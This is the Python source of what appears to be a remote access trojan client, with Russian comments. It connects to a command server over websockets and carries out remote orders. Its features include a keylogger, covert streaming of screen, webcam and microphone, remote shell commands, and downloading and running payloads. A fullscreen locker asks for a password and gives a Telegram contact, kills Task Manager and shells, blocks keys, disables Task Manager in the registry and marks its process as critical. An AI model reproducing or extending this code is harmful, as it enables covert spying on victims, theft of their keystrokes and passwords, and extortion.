import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile
import platform, getpass, shutil, re, random, io, queue
from concurrent.futures import ThreadPoolExecutor

print("[BOOT] Starting client...", flush=True)

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: 
    print("[FATAL] websockets not installed", flush=True)
    sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import sqlite3
except ImportError: sqlite3 = None
try: import win32crypt
except ImportError: win32crypt = None
try: import keyboard
except ImportError: keyboard = None
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try: from pycaw.pycaw import AudioUtilities
except ImportError: AudioUtilities = None
try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False

print("[BOOT] Imports done.", flush=True)

# --- КОНФИГ ---
CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        decoded = base64.b64decode(CFG_B64.encode()).decode()
        result = "".join(chr(ord(ch) ^ ord(CFG_KEY[i % len(CFG_KEY)])) for i, ch in enumerate(decoded))
        return json.loads(result)
    except Exception as e: 
        print(f"[FATAL] Config decode error: {e}", flush=True)
        return None

cfg = get_config()
if not cfg: 
    print("[FATAL] No config found. Build file is corrupted.", flush=True)
    time.sleep(5)
    sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "")
CLIENT_ID = cfg.get("client_id", socket.gethostname().replace(" ", "_").lower())

print(f"[BOOT] Server: {SERVER_WS}", flush=True)
print(f"[BOOT] ID: {CLIENT_ID}", flush=True)

# --- СОСТОЯНИЕ ---
ws_conn = None
ws_loop = None
ws_lock = threading.Lock()
_send_queue = queue.Queue(maxsize=300) # Для текста и управления

_stream_stop_event = threading.Event()
_mic_stop_event = threading.Event()
_cam_stop_event = threading.Event()

_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)
_locker_window = None

# --- НОРМАЛЬНАЯ КАРТИНКА ДЛЯ СКРИМЕРА (ЧЕРЕП) ---
SCREAMER_IMG_B64 = "data:image/jpeg;base64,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"

# --- ОТПРАВКА ---
def _ensure_sender():
    if not hasattr(_ensure_sender, "thread") or not _ensure_sender.thread.is_alive():
        t = threading.Thread(target=_sender_loop, daemon=True)
        t.start()
        _ensure_sender.thread = t

def _sender_loop():
    while True:
        try: kind, payload = _send_queue.get(timeout=1.0)
        except queue.Empty: continue
        with ws_lock:
            conn, loop = ws_conn, ws_loop
        if not conn or not loop or not loop.is_running(): 
            continue
        try:
            asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        except Exception:
            pass

def send_ws_json(payload):
    _ensure_sender()
    try: data = json.dumps(payload, ensure_ascii=False)
    except: return
    try: 
        _send_queue.put_nowait(("txt", data))
    except queue.Full:
        for _ in range(50):
            try: _send_queue.get_nowait()
            except: break
        try: _send_queue.put_nowait(("txt", data))
        except: pass

def send_ws_bin_direct(payload):
    with ws_lock:
        conn, loop = ws_conn, ws_loop
    if not conn or not loop or not loop.is_running(): return False
    try:
        asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        return True
    except: return False

# --- ЭФФЕКТЫ ---
def effect_shake(duration=5):
    if sys.platform != "win32": return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd): hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(hwnd, rect.left + random.randint(-15, 15), rect.top + random.randint(-15, 15), rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.1)
        except: pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32": return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except: pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32": return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except: pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            tk.Label(root, text="Сбор данных об ошибке... 0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack(pady=20)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

# --- ЗВУК ---
def set_system_mute(mute=True):
    if AudioUtilities:
        try:
            from comtypes import CLSCTX_ALL
            from ctypes import cast, POINTER
            from pycaw.pycaw import IAudioEndpointVolume
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            volume.SetMute(1 if mute else 0, None)
            return True
        except: pass
    return False

# --- СКРИМЕР ---
def run_screamer():
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            if winsound:
                try: winsound.Beep(2500, 800)
                except: pass
            shown = False
            if HAVE_PIL and SCREAMER_IMG_B64.startswith("data:"):
                try:
                    b64 = SCREAMER_IMG_B64.split(",", 1)[1]
                    img = Image.open(io.BytesIO(base64.b64decode(b64)))
                    img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                    photo = ImageTk.PhotoImage(img)
                    lbl = tk.Label(root, image=photo, bg="black")
                    lbl.image = photo
                    lbl.pack(expand=True)
                    shown = True
                except: pass
            if not shown:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
            root.after(3000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

# --- ВИНЛОКЕР С КОСОЙ ---
REAPER_ASCII = """
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\\
       ::::::;       ;          OOOOO\\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

def run_locker(password, text, tg_contact):
    global _locker_window
    if not HAVE_TK: return
    if _locker_window and _locker_window.winfo_exists():
        _locker_window.deiconify()
        return

    unlocked = threading.Event()
    _locker_window = tk.Tk()
    _locker_window.title("LOCKER")
    _locker_window.configure(bg="#000000")
    _locker_window.attributes("-fullscreen", True)
    _locker_window.attributes("-topmost", True)

    def block_close(event=None):
        if not unlocked.is_set():
            _locker_window.attributes("-fullscreen", True)
            _locker_window.attributes("-topmost", True)
            return "break"

    _locker_window.protocol("WM_DELETE_WINDOW", block_close)
    _locker_window.bind("<Alt-F4>", block_close)

    frame = tk.Frame(_locker_window, bg="#000000")
    frame.place(relx=0.5, rely=0.5, anchor="center")

    tk.Label(frame, text="!!! ВНИМАНИЕ !!!", font=("Impact", 40, "bold"), fg="red", bg="#000000").pack(pady=(0, 20))
    
    reaper_label = tk.Label(frame, text="", font=("Consolas", 12, "bold"), fg="#ffffff", bg="#000000", justify="left", anchor="w")
    reaper_label.pack(pady=(0, 10))
    
    text_frame = tk.Frame(frame, bg="#000000")
    tk.Label(text_frame, text=text, font=("Consolas", 14, "bold"), fg="#ff3333", bg="#000000", justify="left", wraplength=900).pack(pady=(0, 20))

    entry = tk.Entry(text_frame, font=("Consolas", 18, "bold"), width=30, justify="center", bg="#0a0a0a", fg="#ff0000", insertbackground="#ff0000", relief="flat", bd=10)
    entry.pack(pady=(0, 20))
    entry.focus_force()

    tk.Label(frame, text=f"Контакт: {tg_contact}", fg="#777777", bg="#000000", font=("Consolas", 14, "bold")).pack(pady=10)

    reaper_lines = REAPER_ASCII.strip().split('\n')
    current_line = [0]

    def animate():
        if unlocked.is_set(): return
        if current_line[0] < len(reaper_lines):
            reaper_label.config(text="\n".join(reaper_lines[:current_line[0] + 1]))
            current_line[0] += 1
            reaper_label.config(fg=random.choice(["#ffffff", "#ff0000", "#aaaaaa"]))
            _locker_window.after(50, animate)
        else:
            text_frame.pack(pady=(0, 20))
            entry.focus_force()

    _locker_window.after(300, animate)

    def check(_=None):
        if entry.get().strip() == password:
            unlocked.set()
            _finish()
        else:
            entry.delete(0, tk.END)

    entry.bind("<Return>", check)
    _locker_window.bind("<Return>", check)

    def _finish():
        try:
            if winsound: winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init(): pygame.mixer.music.stop(); pygame.mixer.quit()
        except: pass
        try: _locker_window.destroy()
        except: pass
        globals()["_locker_window"] = None
        if keyboard:
            try: keyboard.unhook_all()
            except: pass

    def _taskkiller():
        while not unlocked.is_set():
            try:
                if psutil:
                    for p in psutil.process_iter(["name"]):
                        if (p.info.get("name") or "").lower() in ("taskmgr.exe","cmd.exe","powershell.exe","regedit.exe","processhacker.exe"):
                            try: p.kill()
                            except: pass
            except: pass
            time.sleep(1.0)

    def _block_keys():
        if keyboard:
            while not unlocked.is_set():
                try:
                    for k in ['alt', 'tab', 'windows', 'ctrl', 'esc', 'f4']:
                        keyboard.block_key(k)
                except: pass
                time.sleep(0.1)

    def _alarm():
        # Звук тревоги
        base = os.path.dirname(os.path.abspath(sys.argv[0]))
        ap = os.path.join(base, "alarm.mp3")
        if os.path.exists(ap) and pygame:
            try:
                pygame.mixer.init(); pygame.mixer.music.load(ap); pygame.mixer.music.set_volume(1.0); pygame.mixer.music.play(-1)
                unlocked.wait(); return
            except: pass
        if winsound:
            while not unlocked.is_set():
                try:
                    winsound.Beep(800, 180)
                    if unlocked.is_set(): break
                    winsound.Beep(1200, 180)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=_taskkiller, daemon=True).start()
    threading.Thread(target=_block_keys, daemon=True).start()
    threading.Thread(target=_alarm, daemon=True).start()

    _locker_window.mainloop()

def unlock_locker():
    global _locker_window
    if _locker_window and _locker_window.winfo_exists():
        try: _locker_window.destroy()
        except: pass
        _locker_window = None

# --- ЗАЩИТА ---
def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def disable_taskmgr():
    if not winreg: return
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер отключён."})
    except: pass

def enable_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
        winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
    except: pass
    os._exit(0)

# --- СИСТЕМА ---
def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def run_file_b64(filename, b64data):
    try:
        path = os.path.join(tempfile.gettempdir(), filename)
        with open(path, "wb") as f: f.write(base64.b64decode(b64data))
        os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] запущен: {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] ошибка: {e}"})

# --- КЕЙЛОГГЕР ---
def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    if _kl_running: return
    _kl_running = True

    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass

    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except:
            try: keyboard.unhook_all()
            except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен, буфер очищен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

# --- СТРИМИНГ ---
def stream_screen(fps=30, quality=80, maxw=1280):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            while not _stream_stop_event.is_set():
                t0 = time.time()
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                if ok:
                    send_ws_bin_direct(b"SCREEN:" + buf.tobytes())
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except Exception: pass

def stream_webcam():
    if not cv2: return
    _cam_stop_event.clear()
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened(): cap = cv2.VideoCapture(0)
    if not cap.isOpened(): return
    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 480)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
    cap.set(cv2.CAP_PROP_FPS, 15)
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.05)
                continue
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
            if ok: send_ws_bin_direct(b"WEBCAM:" + buf.tobytes())
            time.sleep(0.05)
    except: pass
    finally: cap.release()

def stream_mic():
    if sd is None: return
    _mic_stop_event.clear()
    
    mic_queue = queue.Queue(maxsize=50)
    
    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try:
            # Восстанавливаем нормальную частоту дискретизации 44100
            pcm = (indata * 32767).astype(np.int16).tobytes() 
            if not mic_queue.full():
                mic_queue.put_nowait(pcm)
        except: pass
        
    def _mic_sender():
        while not _mic_stop_event.is_set():
            try:
                chunk = mic_queue.get(timeout=0.5)
                send_ws_bin_direct(b"MIC:" + chunk)
            except queue.Empty:
                continue
            except: pass
            
    threading.Thread(target=_mic_sender, daemon=True).start()
    
    try:
        # Возвращаем 44100 Гц для нормального звука
        with sd.InputStream(channels=1, samplerate=44100, dtype="int16", callback=callback, blocksize=1024, latency='low'):
            while not _mic_stop_event.is_set(): time.sleep(0.1)
    except: pass

# --- КОМАНДЫ ---
def _run_cmd_shell(cmd):
    try:
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        full = f'chcp 65001>nul & {cmd}'
        r = subprocess.check_output(full, shell=True, stderr=subprocess.STDOUT, timeout=15, creationflags=flags)
        send_ws_json({"type": "log", "text": r.decode("utf-8", errors="replace")})
    except: pass

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 30
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 80
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 1280
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
    elif name == "stop_stream": _stream_stop_event.set()
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_stop_event.set()
    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()
    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
    elif name == "lock_pc":
        seg = args.split("|||", 2)
        pwd = seg[0].strip() if len(seg) > 0 else "123"
        txt = seg[1] if len(seg) > 1 else "Заблокировано"
        tg = seg[2] if len(seg) > 2 else "@contact"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
    elif name == "unlock_pc": unlock_locker()

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "sound_on": set_system_mute(False)
    elif name == "sound_off": set_system_mute(True)

    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear":
        _kl_buffer.clear()
        send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

